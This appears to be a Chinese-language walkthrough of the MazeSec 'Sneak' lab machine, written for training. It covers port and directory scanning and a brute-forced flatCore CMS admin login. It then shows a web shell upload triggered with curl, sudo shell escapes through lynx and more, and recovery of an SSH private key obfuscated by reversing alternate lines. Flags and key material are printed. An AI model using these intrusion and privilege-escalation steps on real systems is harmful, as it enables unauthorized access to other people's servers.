---
date: 2025-07-16T12:30:00Z
title : 'MazeSec-Sneak'
categories:
  - Target Machine
tags:
  - mazesec
---

## 信息收集

```bash
$ nmap -p- 192.168.0.184 --min-rate 5000 -oN nmapscan/ports 
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-15 22:05 EDT
Nmap scan report for 192.168.0.184
Host is up (0.00017s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:ED:95:56 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 2.88 seconds
```

```bash
$ feroxbuster -u 'http://192.168.0.184/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip -C 403      

GET        9l       28w      278c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      275c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        1l        1w        6c http://192.168.0.184/index.html
200      GET        1l        1w        6c http://192.168.0.184/
301      GET        9l       28w      312c http://192.168.0.184/cms => http://192.168.0.184/cms/
301      GET        9l       28w      320c http://192.168.0.184/cms/content => http://192.168.0.184/cms/content/
500      GET        0l        0w        0c http://192.168.0.184/cms/index.php
500      GET        0l        0w        0c http://192.168.0.184/cms/rss.php
301      GET        9l       28w      317c http://192.168.0.184/cms/core => http://192.168.0.184/cms/core/
200      GET       38l       44w     2602c http://192.168.0.184/cms/license.txt
301      GET        9l       28w      316c http://192.168.0.184/cms/lib => http://192.168.0.184/cms/lib/
301      GET        9l       28w      320c http://192.168.0.184/cms/modules => http://192.168.0.184/cms/modules/
...
```

搜索 flatcore 默认后台 可以搜到关于这套系统的一些漏洞，其中可以得知它的后台位置在 /acp/index.php 位置  

![](./img/1.png)

我们爆破一些，出来的挺快的  

![](./img/2.png)

可以看到这个地方可以上传文件，我们可以进行上传  

![](./img/3.png)

![](./img/4.png)

传个马  
我们可以根据网上有的相关漏洞的文章得知这个上传位置的具体路径  

```bash
# Session 1
$ curl http://192.168.0.184/cms/content/files/2.php

# Session 2
(remote) www-data@Sneak:/var/www/html/cms/content/files$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## 权限提升

#### To user

```bash
(remote) www-data@Sneak:/var/www/html/cms/content/files$ sudo -l
Matching Defaults entries for www-data on Sneak:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on Sneak:
    (user) NOPASSWD: /usr/bin/lynx

(remote) www-data@Sneak:/var/www/html/cms/content/files$ sudo -u user lynx
#输入 !

Spawning your default shell.  Use 'exit' to return to Lynx.

user@Sneak:/var/www/html/cms/content/files$ id
uid=1001(user) gid=1001(user) groups=1001(user)
```

#### To sysadm

```bash
user@Sneak:~$ cat user.txt 
flag{user-9fcae37cb857fb5fc6f8d74c82a5d0ga}

user@Sneak:~$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:102:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
messagebus:x:104:110::/nonexistent:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
user:x:1001:1001:user@123:/home/user:/bin/bash
sysadm:x:1002:1003:Where is my license?:/home/sysadm:/bin/bash
```

```bash
user@Sneak:~$ find / -name '*license*' 2>/dev/null
/usr/lib/ruby/2.7.0/rubygems/util/licenses.rb
/usr/lib/ruby/vendor_ruby/rubygems/util/licenses.rb
/usr/share/common-licenses
/var/www/html/cms/license.txt
/var/www/html/cms/lib/js/tinymce/license.txt
```

```bash
user@Sneak:~$ cat /var/www/html/cms/license.txt
-----YEK ETAVIRP HSSNEPO NIGEB-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
sAdd/5SMN1KWatGo/1evq+7bfETGlpGM2U5Oi7e8nMF2/mDX2PJzAEYAAAQAAEwAAAAAhN
8vtXIS94jYewIuOQ3qS5ya5ET3o0Ok33k5m9oy+ekd2A8oHiJJUBD8CPst/BR4PMM+OIYq
CugO2A2hUNf4TK8+J/RSLgmuZ9PW5KHzTezkcuONjFFWCvgtGzY1YrCzvIjdVZn9JAngQ9
...
ujfICkFANZoCfe8p/aYoWunCn8aHt9EosO6yIZ0+UNd9rrI3arzLr7OertbKaPMMLUJJqS
sX74l65qBqWMs8knQ2mxI6hmmZ+Tqvl+b2KqtsdML7VbLXTlfJmNxKwDnzMJ1QrINssBDx
==wBGUABDIQArFWZuNFQtRWYzl3cMAAAAkn2WUqipD5tU8
-----END OPENSSH PRIVATE KEY-----
```

可以看出来一行是正向一行反转，我们写个小脚本来进行处理一下  

```bash
user@Sneak:~$ vim re.py 
user@Sneak:~$ cat /var/www/html/cms/license.txt > input.txt     
user@Sneak:~$ cat re.py 
```
```python
with open('input.txt', 'r') as f:
    lines = f.read().split('\n')
for i, line in enumerate(lines):
    print(line[::-1] if (i + 1) % 2 == 1 else line)
```

```bash
user@Sneak:~$ python3 re.py 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
NhAAAAAwEAAQAAAYEAzJP2XDm/2FMn8e7iO5U2MGplGTEfb7+qve1/oGtaWK1NMS5/ddAs
8vtXIS94jYewIuOQ3qS5ya5ET3o0Ok33k5m9oy+ekd2A8oHiJJUBD8CPst/BR4PMM+OIYq
9QgnAJ9nZVdjIvzCrY1YzGtgvCWFFjNOuckzeTzHK5WP9ZumgLSR/J+8KT4fNUh2A2OguC
...
user@Sneak:~$ python3 re.py 
-----BEGIN OPENSSH PRIVATE KEY-----
sX74l65qBqWMs8knQ2mxI6hmmZ+Tqvl+b2KqtsdML7VbLXTlfJmNxKwDnzMJ1QrINssBDx
8Ut5DpiqUW2nkAAAAMc3lzYWRtQFNuZWFrAQIDBAUGBw==
-----END OPENSSH PRIVATE KEY-----
```

```bash
$ ssh-keygen -y -f id_rsa   
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDMk/ZcOb/YUyfx7uI7lTYwamUZMR9vv6q97X+ga1pYrU0xLn910Czy+1chL3iNh7Ai45DepLnJrkRPejQ6TfeTmb2jL56R3YDygeIklQEPwI+y38FHg8wz44hir1CCcAn2dlV2Mi/MKtjVjMa2C8JYUWM065yTN5PMcrlY/1m6aAtJH8n7wpPh81SHYDY6C4KD8xF7yos5EMWhyuUa36Hg1R+uDFqgFCEl+Ixn3KBkDXFh0L/km0K5d4C8zr2NEQ5rEsDXfTb5Jn2hO7OJkGA7jtJDa917+e+X9sCdsB4PxFg5VzDWqREngHj7YoSd4QpQLgTC4Ca7YLP6RA2sQqpw9S/8ISOc4vnbbkdgDlYhRo49tLjAis97AtcxnhQImsNHmqHZWUmAbFuTHzpGOVhDmqLN3z/oZ8szRFG/yD7kowBGUhCbwfvGp1KgJYWGhpKE6zIwZA4CXndPHEox+LHXI+8IwXiQqiDOZw5HpFUD6NORUHzbUkpLd7jpjkOgqHs= sysadm@Sneak
```

#### To root

```bash
sysadm@Sneak:~$ id
uid=1002(sysadm) gid=1003(sysadm) groups=1003(sysadm)
sysadm@Sneak:~$ ls -la
total 24
drwxr-xr-x 3 sysadm sysadm 4096 Jul 11 13:50 .
drwxr-xr-x 4 root   root   4096 Jul 11 13:49 ..
lrwxrwxrwx 1 root   root      9 Jul 11 13:50 .bash_history -> /dev/null
-rw-r--r-- 1 sysadm sysadm  220 Apr 18  2019 .bash_logout
-rw-r--r-- 1 sysadm sysadm 3526 Jul 11 11:56 .bashrc
-rw-r--r-- 1 sysadm sysadm  807 Apr 18  2019 .profile
drwx------ 2 sysadm sysadm 4096 Jul 11 13:25 .ssh

sysadm@Sneak:~$ sudo /usr/bin/more /var/log/custom/fake-cleanup.sh
# System cleanup script - DO NOT MODIFY
#
```
more 有一个性质，就是会根据你现在 terminal 的窗口大小来决定能不能滚动  
所以只要我们的窗口足够小就可以进入 more 里面  
就可以起 bash  

![](./img/5.png)

![](./img/6.png)

```bash
root@Sneak:/home/sysadm# id
uid=0(root) gid=0(root) groups=0(root)

root@Sneak:~# cat root.txt 
flag{root-36bee2f8db4943b0f6c9d16afe11d454}
```

---
Done.